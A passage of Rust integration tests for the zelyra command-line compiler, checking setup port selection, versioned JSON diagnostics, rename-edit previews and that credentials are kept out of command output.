        "doctor",
        example("machine_form.zyl").to_str().unwrap(),
        "--env-file",
        env_file.to_str().unwrap(),
        "--port",
        &free_test_port(),
        "--json",
    ]);
    assert!(
        !output.status.success(),
        "doctor unexpectedly accepted an unavailable database"
    );
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["status"], "failed");
    let database_check = document["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|check| check["name"] == "database")
        .expect("doctor should report a database check");
    assert_eq!(database_check["status"], "fail");
    assert_eq!(database_check["category"], "connectivity");
    assert!(database_check["message"]
        .as_str()
        .unwrap()
        .contains("mariadb"));
    let combined = format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(!combined.contains(secret));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn setup_selects_free_ports_for_a_new_local_environment() {
    let directory = temporary_directory("setup-free-ports");
    fs::create_dir_all(&directory).unwrap();
    fs::write(
        directory.join("zelyra.toml"),
        "[database.main]\nengine = \"mariadb\"\n",
    )
    .unwrap();
    let web_listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
    let requested_web_port = web_listener.local_addr().unwrap().port();
    let database_listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
    let requested_database_port = database_listener.local_addr().unwrap().port();
    fs::write(
        directory.join(".env.example"),
        format!(
            "ZELYRA_DB_HOST_PORT={requested_database_port}\nZELYRA_DATABASE_MAIN_URL=mariadb://zelyra:change-me@127.0.0.1:${{ZELYRA_DB_HOST_PORT:-3306}}/zelyra_app\nMARIADB_DATABASE=zelyra_app\nMARIADB_USER=zelyra\nMARIADB_PASSWORD=change-me\nMARIADB_ROOT_PASSWORD=change-me-root\n# ZELYRA_HOST_PORT={requested_web_port}\n"
        ),
    )
    .unwrap();

    let output = run(&["setup", directory.to_str().unwrap()]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("selected free port"));
    let env_file = fs::read_to_string(directory.join(".env")).unwrap();
    assert!(env_file.contains("ZELYRA_HOST_PORT="));
    assert!(!env_file.contains(&format!("ZELYRA_HOST_PORT={requested_web_port}")));
    assert!(!env_file.contains(&format!("ZELYRA_DB_HOST_PORT={requested_database_port}")));
    assert!(env_file.contains("${ZELYRA_DB_HOST_PORT:-3306}"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn setup_rejects_web_server_port_without_the_web_assistant() {
    let directory = temporary_directory("setup-port-without-web");
    fs::create_dir_all(&directory).unwrap();
    let output = run(&["setup", directory.to_str().unwrap(), "--port", "3031"]);
    assert_eq!(output.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&output.stderr).contains("--port requires --web"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn setup_rejects_an_explicitly_occupied_host_port_without_creating_env() {
    let directory = temporary_directory("setup-explicit-port-conflict");
    fs::create_dir_all(&directory).unwrap();
    fs::write(
        directory.join("zelyra.toml"),
        "[database.main]\nengine = \"mariadb\"\n",
    )
    .unwrap();
    let listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
    let occupied_port = listener.local_addr().unwrap().port().to_string();
    let output = run(&[
        "setup",
        directory.to_str().unwrap(),
        "--host-port",
        &occupied_port,
    ]);
    assert_eq!(output.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&output.stderr).contains("already in use"));
    assert!(!directory.join(".env").exists());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn setup_refuses_to_change_a_static_database_url_port() {
    let directory = temporary_directory("setup-static-database-url");
    fs::create_dir_all(&directory).unwrap();
    fs::write(
        directory.join("zelyra.toml"),
        "[database.main]\nengine = \"mariadb\"\n",
    )
    .unwrap();
    let listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
    let occupied_port = listener.local_addr().unwrap().port();
    fs::write(
        directory.join(".env.example"),
        format!(
            "ZELYRA_DB_HOST_PORT={occupied_port}\nDATABASE_URL=mariadb://zelyra:change-me@127.0.0.1:{occupied_port}/zelyra_app\nMARIADB_PASSWORD=change-me\nMARIADB_ROOT_PASSWORD=change-me-root\n"
        ),
    )
    .unwrap();

    let output = run(&["setup", directory.to_str().unwrap()]);
    assert_eq!(output.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&output.stderr).contains("cannot safely select"));
    assert!(!directory.join(".env").exists());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn setup_rejects_a_directory_without_a_mariadb_scaffold() {
    let directory = temporary_directory("setup-missing-scaffold");
    fs::create_dir_all(&directory).unwrap();
    let output = run(&["setup", directory.to_str().unwrap()]);
    assert_eq!(output.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&output.stderr).contains("E-SETUP-001"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn setup_guides_the_reported_absolute_path_typo_and_minimal_init_flow() {
    let working_directory = std::env::temp_dir();
    let directory = temporary_directory("setup-human-onboarding");
    let relative_directory = format!("./{}", directory.file_name().unwrap().to_string_lossy());
    let project = directory.join("test_a");
    fs::create_dir_all(&directory).unwrap();
    fs::create_dir_all(&project).unwrap();
    let run_from = |working_directory: &Path, arguments: &[&str]| {
        Command::new(binary())
            .current_dir(working_directory)
            .args(arguments)
            .output()
            .expect("zelyra binary should run")
    };

    let mistaken_absolute = format!(
        "/{}/test_a",
        directory.file_name().unwrap().to_string_lossy()
    );
    let relative_project = format!("{relative_directory}/test_a");
    let setup_typo = run_from(&working_directory, &["setup", &mistaken_absolute]);
    assert_eq!(setup_typo.status.code(), Some(1));
    let typo_error = String::from_utf8_lossy(&setup_typo.stderr);
    assert!(typo_error.contains("does not exist"), "{typo_error}");
    assert!(typo_error.contains("zelyra setup ./"), "{typo_error}");

    let init = run_from(&working_directory, &["init", &relative_project]);
    assert!(
        init.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&init.stdout),
        String::from_utf8_lossy(&init.stderr)
    );

    let setup_typo_after_init = run_from(&working_directory, &["setup", &mistaken_absolute]);
    assert_eq!(setup_typo_after_init.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&setup_typo_after_init.stderr).contains("zelyra setup ./"));

    let setup_minimal_project = run_from(&project, &["setup"]);
    assert!(setup_minimal_project.status.success());
    let setup_output = String::from_utf8_lossy(&setup_minimal_project.stdout);
    assert!(setup_output.contains("kept existing"), "{setup_output}");
    assert!(setup_output.contains("no credentials were changed or printed"));
    assert!(project.join(".env").is_file());
    assert_eq!(fs::read_to_string(project.join(".env")).unwrap(), "");

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn invalid_check_json_keeps_human_logs_off_stdout() {
    let invalid_sql = example("invalid_sql.zyl");
    let output = run(&["check", invalid_sql.to_str().unwrap(), "--format", "json"]);
    assert!(!output.status.success());
    assert!(output.stderr.is_empty());
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["schema_version"], "1");
    assert_eq!(document["success"], false);
    let diagnostics = document["diagnostics"].as_array().unwrap();
    assert!(!diagnostics.is_empty());
    assert!(diagnostics
        .iter()
        .any(|diagnostic| diagnostic["code"] == "E-NAME-001"));
    assert!(diagnostics.iter().all(|diagnostic| {
        diagnostic["code"].as_str().is_some()
            && diagnostic["severity"] == "error"
            && diagnostic["file"].as_str().is_some()
            && diagnostic["span"]["start"]["offset"].is_number()
            && diagnostic["span"]["end"]["offset"].is_number()
    }));
}

#[test]
fn machine_diagnostics_use_project_relative_paths() {
    let path = example("invalid_sql.zyl").canonicalize().unwrap();
    let output = run(&["check", path.to_str().unwrap(), "--format=json"]);
    assert_eq!(output.status.code(), Some(1));
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(
        document["diagnostics"][0]["file"],
        "examples/invalid_sql.zyl"
    );
}

#[test]
fn machine_impact_uses_project_relative_entry_paths() {
    let path = example("auth_crud_api.zyl").canonicalize().unwrap();
    let output = run(&["impact", path.to_str().unwrap(), "--format=json"]);
    assert!(output.status.success());
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["entry"], "examples/auth_crud_api.zyl");
}

#[test]
fn lexer_and_parser_errors_have_versioned_json_diagnostics() {
    let lexer_path = temporary_source("lexer-error", "fn main() { @ }");
    let lexer_output = run(&["check", lexer_path.to_str().unwrap(), "--format=json"]);
    assert_eq!(lexer_output.status.code(), Some(1));
    let lexer_document: serde_json::Value = serde_json::from_slice(&lexer_output.stdout).unwrap();
    assert_eq!(lexer_document["diagnostics"][0]["code"], "E-LEX-001");

    let parser_path = temporary_source("parser-error", "fn main( { }");
    let parser_output = run(&["check", parser_path.to_str().unwrap(), "--format=json"]);
    assert_eq!(parser_output.status.code(), Some(1));
    let parser_document: serde_json::Value = serde_json::from_slice(&parser_output.stdout).unwrap();
    assert_eq!(parser_document["diagnostics"][0]["code"], "E-PARSE-001");
}

#[test]
fn unicode_positions_use_documented_utf8_byte_offsets() {
    let source = "fn main() { print(\"ä\") @ }";
    let path = temporary_source("unicode-error", source);
    let output = run(&["check", path.to_str().unwrap(), "--format=json"]);
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let offset = document["diagnostics"][0]["span"]["start"]["offset"]
        .as_u64()
        .unwrap() as usize;
    assert_eq!(offset, source.find('@').unwrap());
}

#[test]
fn empty_source_is_a_valid_deterministic_context() {
    let path = temporary_source("empty", "");
    let first = run(&["context", path.to_str().unwrap(), "--format=json"]);
    let second = run(&["context", path.to_str().unwrap(), "--format=json"]);
    assert!(first.status.success());
    assert_eq!(first.stdout, second.stdout);
    let document: serde_json::Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(document["command"], "context");
    assert_eq!(document["success"], true);
    assert!(document["declarations"]["tables"].is_array());
}

#[test]
fn config_reports_effective_optional_features_without_secret_values() {
    let (project_directory, source_path) = temporary_project_source("config", "fn main() {}\n");
    fs::write(
        project_directory.join("zelyra.toml"),
        "[project]\nname = \"config-test\"\nversion = \"0.1.39\"\nzelyra = \"0.1\"\n\n[features]\napi = false\ncrud = false\n",
    )
    .unwrap();
    fs::write(
        project_directory.join(".env"),
        "ZELYRA_FEATURE_CRUD=true\nDATABASE_URL=mariadb://user:super-secret@localhost/app\n",
    )
    .unwrap();

    let output = run(&["config", source_path.to_str().unwrap(), "--format=json"]);
    assert!(output.status.success());
    assert!(output.stderr.is_empty());
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["schema_version"], "1");
    assert_eq!(document["command"], "config");
    assert_eq!(document["features"]["api"]["enabled"], false);
    assert_eq!(document["features"]["api"]["source"], "zelyra.toml");
    assert_eq!(document["features"]["crud"]["enabled"], true);
    assert_eq!(document["features"]["crud"]["source"], ".env");
    assert!(!String::from_utf8_lossy(&output.stdout).contains("super-secret"));
    assert_eq!(document["project"]["config_file"], "zelyra.toml");
    fs::remove_dir_all(project_directory).unwrap();
}

#[test]
fn disabled_api_feature_rejects_api_source() {
    let (project_directory, source_path) = temporary_project_source(
        "disabled-api",
        "api GET \"/echo\" { handler echo input { value: String } output String } fn echo(value: String) -> String { return value } fn main() { }",
    );
    fs::write(
        project_directory.join("zelyra.toml"),
        "[project]\nname = \"feature-test\"\nversion = \"0.1.39\"\nzelyra = \"0.1\"\n\n[features]\napi = false\n",
    )
    .unwrap();
    let output = run(&["check", source_path.to_str().unwrap(), "--format=json"]);
    assert_eq!(output.status.code(), Some(1));
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["diagnostics"][0]["code"], "E-FEATURE-001");
    fs::remove_dir_all(project_directory).unwrap();
}

#[test]
fn edit_json_is_preview_only_by_default_and_applies_explicitly() {
    let (project_directory, source_path) =
        temporary_project_source("edit-source", "fn greet() { greet() }\nfn main() {}\n");
    let request_path = source_path.with_file_name("change.json");
    let request = format!(
        "{{\"schema_version\":\"1\",\"entry\":{},\"expected_source_fingerprint\":\"fnv1a64:860a2a12aa4d2f8d\",\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"function\",\"from\":\"greet\",\"to\":\"welcome\"}}]}}",
        serde_json::to_string(source_path.to_str().unwrap()).unwrap()
    );
    fs::write(&request_path, request).expect("edit request should be written");

    let first = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    let second = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert!(
        first.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&first.stdout),
        String::from_utf8_lossy(&first.stderr)
    );
    assert_eq!(first.stdout, second.stdout);
    assert!(first.stderr.is_empty());
    assert_eq!(
        fs::read_to_string(&source_path).unwrap(),
        "fn greet() { greet() }\nfn main() {}\n"
    );
    let document: serde_json::Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(document["command"], "edit");
    assert_eq!(document["success"], true);
    assert_eq!(document["preview"]["applied"], false);
    assert_eq!(
        document["preview"]["affected_files"],
        serde_json::json!(["main.zyl"])
    );
    assert_eq!(document["preview"]["changed_tokens"], 2);

    fs::write(&source_path, "fn changed() {}\nfn main() {}\n").expect("source should change");
    let stale = run(&[
        "edit",
        "--format=json",
        "--apply",
        request_path.to_str().unwrap(),
    ]);
    assert!(!stale.status.success());
    let stale_document: serde_json::Value = serde_json::from_slice(&stale.stdout).unwrap();
    assert_eq!(stale_document["diagnostics"][0]["code"], "E-EDIT-004");
    assert_eq!(
        fs::read_to_string(&source_path).unwrap(),
        "fn changed() {}\nfn main() {}\n"
    );

    fs::write(&source_path, "fn greet() { greet() }\nfn main() {}\n")
        .expect("source should be restored");
    let applied = run(&[
        "edit",
        "--format=json",
        "--apply",
        request_path.to_str().unwrap(),
    ]);
    assert!(applied.status.success());
    let applied_document: serde_json::Value = serde_json::from_slice(&applied.stdout).unwrap();
    assert_eq!(applied_document["preview"]["apply_requested"], true);
    assert_eq!(applied_document["preview"]["applied"], true);
    assert_eq!(
        fs::read_to_string(&source_path).unwrap(),
        "fn welcome() { welcome() }\nfn main() {}\n"
    );
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn edit_preview_reports_capability_effects_of_renamed_functions_and_callers() {
    let source = "fn load_data() -> Int uses Database(read) { return sql<Int> { SELECT 1 } }\nfn page_data() -> Int uses Database(read) { return load_data() }\nfn main() {}\n";
    let (project_directory, source_path) = temporary_project_source("edit-effects", source);
    fs::write(
        project_directory.join("zelyra.toml"),
        "[project]\nname = \"edit-test\"\nversion = \"0.1.39\"\nzelyra = \"0.1\"\n\n[capabilities]\ndatabase_read = true\ndatabase_write = false\n",
    )
    .expect("project config should grant read-only SQL");
    let request_path = source_path.with_file_name("change.json");
    fs::write(
        &request_path,
        format!(
            "{{\"schema_version\":\"1\",\"entry\":{},\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"function\",\"from\":\"load_data\",\"to\":\"read_data\"}}]}}",
            serde_json::to_string(source_path.to_str().unwrap()).unwrap()
        ),
    )
    .expect("edit request should be written");

    let output = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let effects = document["preview"]["affected_effects"].as_array().unwrap();
    assert!(effects.iter().any(|effect| {
        effect["function"] == "read_data"
            && effect["relation"] == "renamed_function"
            && effect["declared_capabilities"] == serde_json::json!(["Database(read)"])
    }));
    assert!(effects.iter().any(|effect| {
        effect["function"] == "page_data"
            && effect["relation"] == "caller_of_renamed_function"
            && effect["declared_capabilities"] == serde_json::json!(["Database(read)"])
    }));
    assert_eq!(fs::read_to_string(&source_path).unwrap(), source);
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn edit_requires_a_versioned_request_and_project_local_zelyra_source() {
    let (project_directory, source_path) =
        temporary_project_source("edit-boundary", "fn greet() {}\n");
    let request_path = project_directory.join("change.json");
    fs::write(
        &request_path,
        format!(
            "{{\"entry\":{}}}",
            serde_json::to_string(source_path.to_str().unwrap()).unwrap()
        ),
    )
    .expect("unversioned edit request should be written");
    let unversioned = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert_eq!(unversioned.status.code(), Some(1));
    let unversioned_document: serde_json::Value =
        serde_json::from_slice(&unversioned.stdout).unwrap();
    assert_eq!(unversioned_document["diagnostics"][0]["code"], "E-EDIT-001");

    fs::write(
        &request_path,
        format!(
            "{{\"schema_version\":\"999\",\"entry\":{}}}",
            serde_json::to_string(source_path.to_str().unwrap()).unwrap()
        ),
    )
    .expect("unsupported edit request should be written");
    let unsupported = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert_eq!(unsupported.status.code(), Some(1));
    let unsupported_document: serde_json::Value =
        serde_json::from_slice(&unsupported.stdout).unwrap();
    assert_eq!(unsupported_document["diagnostics"][0]["code"], "E-EDIT-001");

    fs::write(
        &request_path,
        "{\"schema_version\":\"1\",\"entry\":\"/tmp/not-a-zelyra-project.zyl\",\"operations\":[]}",
    )
    .expect("external edit request should be written");
    let external = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert_eq!(external.status.code(), Some(1));
    let external_document: serde_json::Value = serde_json::from_slice(&external.stdout).unwrap();
    assert_eq!(external_document["diagnostics"][0]["code"], "E-EDIT-005");
    assert_eq!(fs::read_to_string(source_path).unwrap(), "fn greet() {}\n");
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn edit_rejects_a_semantically_invalid_baseline_or_result() {
    let (project_directory, source_path) =
        temporary_project_source("edit-semantic", "fn greet() {}\nfn main() {}\n");
    let request_path = project_directory.join("change.json");
    let request = format!(
        "{{\"schema_version\":\"1\",\"entry\":{},\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"function\",\"from\":\"main\",\"to\":\"greet\"}}]}}",
        serde_json::to_string(source_path.to_str().unwrap()).unwrap()
    );
    fs::write(&request_path, request).expect("semantic edit request should be written");
    let output = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert_eq!(output.status.code(), Some(1));
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["success"], false);
    assert_eq!(document["preview"]["available"], false);
    assert_eq!(document["diagnostics"][0]["code"], "E-NAME-001");
    assert_eq!(
        fs::read_to_string(&source_path).unwrap(),
        "fn greet() {}\nfn main() {}\n"
    );
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn edit_does_not_rename_a_shadowing_local_binding() {
    let (project_directory, source_path) = temporary_project_source(
        "edit-scope",
        "fn greet() { greet = 1\n print(greet) }\nfn main() { greet() }\n",
    );
    let request_path = project_directory.join("change.json");
    let request = format!(
        "{{\"schema_version\":\"1\",\"entry\":{},\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"function\",\"from\":\"greet\",\"to\":\"welcome\"}}]}}",
        serde_json::to_string(source_path.to_str().unwrap()).unwrap()
    );
    fs::write(&request_path, request).expect("scoped edit request should be written");
    let output = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["preview"]["changed_tokens"], 2);
    assert_eq!(document["preview"]["changes"].as_array().unwrap().len(), 2);
    assert_eq!(
        fs::read_to_string(&source_path).unwrap(),
        "fn greet() { greet = 1\n print(greet) }\nfn main() { greet() }\n"
    );
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn edit_renames_type_and_record_references_through_the_cli() {
    let (project_directory, source_path) = temporary_project_source(
        "edit-types",
        "type CustomerId = Id\nstruct Customer { id: CustomerId }\nfn load(id: CustomerId) -> CustomerId { return id }\nfn make(id: CustomerId) -> Customer { return Customer { id: id } }\nfn main() {}\n",
    );
    let request_path = project_directory.join("change.json");
    let request = format!(
        "{{\"schema_version\":\"1\",\"entry\":{},\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"type\",\"from\":\"CustomerId\",\"to\":\"ClientId\"}},{{\"kind\":\"rename\",\"symbol\":\"record\",\"from\":\"Customer\",\"to\":\"Client\"}}]}}",
        serde_json::to_string(source_path.to_str().unwrap()).unwrap()
    );
    fs::write(&request_path, request).expect("type edit request should be written");
    let output = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["preview"]["changed_tokens"], 8);
    assert_eq!(
        fs::read_to_string(&source_path).unwrap(),
        "type CustomerId = Id\nstruct Customer { id: CustomerId }\nfn load(id: CustomerId) -> CustomerId { return id }\nfn make(id: CustomerId) -> Customer { return Customer { id: id } }\nfn main() {}\n"
    );
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn edit_renames_tables_views_forms_and_cruds_through_the_cli() {
    let machine_source = fs::read_to_string(example("machine_form.zyl"))
        .expect("machine form example should be readable");
    let (machine_directory, machine_path) =
        temporary_project_source("edit-resources", &machine_source);
    let machine_request_path = machine_directory.join("change.json");
    let machine_request = format!(
        "{{\"schema_version\":\"1\",\"entry\":{},\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"table\",\"from\":\"machines\",\"to\":\"equipment\"}},{{\"kind\":\"rename\",\"symbol\":\"form\",\"from\":\"MachineCreate\",\"to\":\"MachineEditor\"}},{{\"kind\":\"rename\",\"symbol\":\"crud\",\"from\":\"Machine\",\"to\":\"MachineAdmin\"}}]}}",
        serde_json::to_string(machine_path.to_str().unwrap()).unwrap()
    );
    fs::write(&machine_request_path, machine_request)
        .expect("resource edit request should be written");
    let machine_output = run(&[
        "edit",
        "--format=json",
        machine_request_path.to_str().unwrap(),
    ]);
    assert!(
        machine_output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&machine_output.stdout),
        String::from_utf8_lossy(&machine_output.stderr)
    );
    let machine_document: serde_json::Value =
        serde_json::from_slice(&machine_output.stdout).unwrap();
    assert_eq!(machine_document["preview"]["changed_tokens"], 8);
    assert_eq!(fs::read_to_string(&machine_path).unwrap(), machine_source);
    fs::remove_dir_all(machine_directory).expect("machine project should be removed");

    let view_source =
        fs::read_to_string(example("views.zyl")).expect("view example should be readable");
    let (view_directory, view_path) = temporary_project_source("edit-view", &view_source);
    let view_request_path = view_directory.join("change.json");
    let view_request = format!(
        "{{\"schema_version\":\"1\",\"entry\":{},\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"view\",\"from\":\"SiteShell\",\"to\":\"AppShell\"}}]}}",
        serde_json::to_string(view_path.to_str().unwrap()).unwrap()
    );
    fs::write(&view_request_path, view_request).expect("view edit request should be written");
    let view_output = run(&["edit", "--format=json", view_request_path.to_str().unwrap()]);
    assert!(
        view_output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&view_output.stdout),
        String::from_utf8_lossy(&view_output.stderr)
    );
    let view_document: serde_json::Value = serde_json::from_slice(&view_output.stdout).unwrap();
    assert_eq!(view_document["preview"]["changed_tokens"], 2);
    assert_eq!(fs::read_to_string(&view_path).unwrap(), view_source);
    fs::remove_dir_all(view_directory).expect("view project should be removed");
}

#[test]
fn edit_renames_view_components_in_declarations_and_html() {
    let (project_directory, source_path) = temporary_project_source(
        "edit-components",
        "component Badge { html { <strong>Ready</strong> } }\nview Shell { html { <Badge /><slot /> } }\n",
    );
    let request_path = project_directory.join("change.json");
    let request = format!(
        "{{\"schema_version\":\"1\",\"entry\":{},\"operations\":[{{\"kind\":\"rename\",\"symbol\":\"component\",\"from\":\"Badge\",\"to\":\"StatusBadge\"}}]}}",
        serde_json::to_string(source_path.to_str().unwrap()).unwrap()
    );
    fs::write(&request_path, request).expect("component edit request should be written");
    let output = run(&["edit", "--format=json", request_path.to_str().unwrap()]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["preview"]["changed_tokens"], 2);
    assert!(document["preview"]["changes"]
        .as_array()
        .unwrap()
        .iter()
        .all(|change| change["from"] == "Badge" && change["to"] == "StatusBadge"));
    assert_eq!(
        fs::read_to_string(&source_path).unwrap(),
        "component Badge { html { <strong>Ready</strong> } }\nview Shell { html { <Badge /><slot /> } }\n"
    );
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn context_exposes_safe_structural_project_information() {
    let auth_example = example("auth_crud_api.zyl");
    let output = run(&["context", auth_example.to_str().unwrap(), "--format=json"]);
    assert!(output.status.success());
    assert!(output.stderr.is_empty());
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["schema_version"], "1");
    assert_eq!(document["project"]["entry"], "examples/auth_crud_api.zyl");
    assert!(document["declarations"]["tables"]
        .as_array()
        .unwrap()
        .iter()
        .any(|table| table["name"] == "customers"));
    assert!(document["declarations"]["cruds"]
        .as_array()
        .unwrap()
        .iter()
        .any(|crud| crud["table"] == "customers"));
    assert_eq!(
        document["database"]["connection_model"],
        "single-project-wide-connection"
    );
    assert_eq!(
        document["database"]["consumers"][0]["connection_environment"],
        "DATABASE_URL"
    );
    assert_eq!(document["database"]["credentials_included"], false);
    assert!(!String::from_utf8_lossy(&output.stdout).contains("mariadb://"));
}

#[test]
fn reports_the_full_compiler_version() {
    for arguments in [["--version"], ["-V"], ["version"]] {
        let output = run(&arguments);
        assert!(output.status.success());
        assert!(output.stderr.is_empty());
        assert_eq!(
            String::from_utf8(output.stdout).unwrap(),
            format!("zelyra {}\n", env!("CARGO_PKG_VERSION"))
        );
    }
}

#[test]
fn update_rejects_unknown_arguments_without_network_or_file_changes() {
    for arguments in [
        &["update", "--force"][..],
        &["update", "--check", "extra"][..],
    ] {
        let output = run(arguments);
        assert_eq!(output.status.code(), Some(2));
        assert!(output.stdout.is_empty());
        assert!(String::from_utf8_lossy(&output.stderr).contains("zelyra update [--check]"));
    }
}

#[test]
fn context_exposes_view_slot_structure_without_rendered_content() {
    let path = example("view_composition.zyl");
    let output = run(&["context", path.to_str().unwrap(), "--format=json"]);
    assert!(output.status.success());
    assert!(output.stderr.is_empty());
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let shell = document["declarations"]["views"]
        .as_array()
        .unwrap()
        .iter()
        .find(|view| view["name"] == "AppShell")
        .expect("AppShell should be present");
    assert_eq!(
        shell["slots"],
        serde_json::json!([
            { "name": "header", "fallback": true },
            { "name": "default", "fallback": false },
            { "name": "footer", "fallback": true }
        ])
    );
    assert!(!String::from_utf8_lossy(&output.stdout).contains("Describe intent"));
}

#[test]
fn context_exposes_crud_layout_slot_names_without_rendered_content() {
    let path = example("view_showcase.zyl");
    let output = run(&["context", path.to_str().unwrap(), "--format=json"]);
    let repeated = run(&["context", path.to_str().unwrap(), "--format=json"]);
    assert!(output.status.success());
    assert!(output.stderr.is_empty());
    assert_eq!(output.stdout, repeated.stdout);
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let customer_crud = document["declarations"]["cruds"]
        .as_array()
        .unwrap()
        .iter()
        .find(|crud| crud["name"] == "Customer")
        .expect("Customer CRUD should be present");
    assert_eq!(customer_crud["layout"], "CustomerShell");
    assert_eq!(customer_crud["layout_slots"][0]["name"], "header");
    assert_eq!(customer_crud["layout_slots"][1]["name"], "intro");
    assert!(customer_crud["layout_slots"][0]["span"]["start"]["offset"]
        .as_u64()
        .is_some());
    assert!(!String::from_utf8_lossy(&output.stdout).contains("Manage customer records"));
}

#[test]
fn reports_unknown_crud_layout_slot_with_stable_json_diagnostic() {
    let source = r#"
        view Shell { html { <main><slot /></main> } }
        table customers { id: Id primary auto }
        crud Customer -> customers {
            layout: Shell
            slots { heading { html { <h1>Customers</h1> } } }
        }
    "#;
    let (project_directory, source_path) =
        temporary_project_source("invalid-crud-layout-slot", source);
    let output = run(&["check", source_path.to_str().unwrap(), "--format=json"]);
    assert_eq!(output.status.code(), Some(1));
    assert!(output.stderr.is_empty());
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(document["schema_version"], "1");
    assert_eq!(document["success"], false);
    assert_eq!(document["diagnostics"][0]["code"], "E-VIEW-031");
    fs::remove_dir_all(project_directory).expect("temporary project should be removed");
}

#[test]
fn impact_can_focus_on_a_known_node_with_versioned_json() {
    let path = example("auth_crud_api.zyl");
    let first = run(&[
        "impact",
        path.to_str().unwrap(),
        "--symbol",
        "table:customers",
        "--format=json",
    ]);
    let second = run(&[
        "impact",
        path.to_str().unwrap(),
        "--symbol",
        "table:customers",
        "--format=json",
    ]);
    assert!(first.status.success());
    assert!(first.stderr.is_empty());
    assert_eq!(first.stdout, second.stdout);
    let document: serde_json::Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(document["schema_version"], "1");
    assert_eq!(document["command"], "impact");
    assert_eq!(document["success"], true);
    assert_eq!(document["impact"]["focus"], "table:customers");
    assert!(document["impact"]["references"]
        .as_array()
        .unwrap()
        .iter()
        .any(|reference| reference["to"] == "table:customers"));

    let unknown = run(&[
        "impact",
        path.to_str().unwrap(),
        "--symbol",
        "table:missing",
        "--format=json",
    ]);
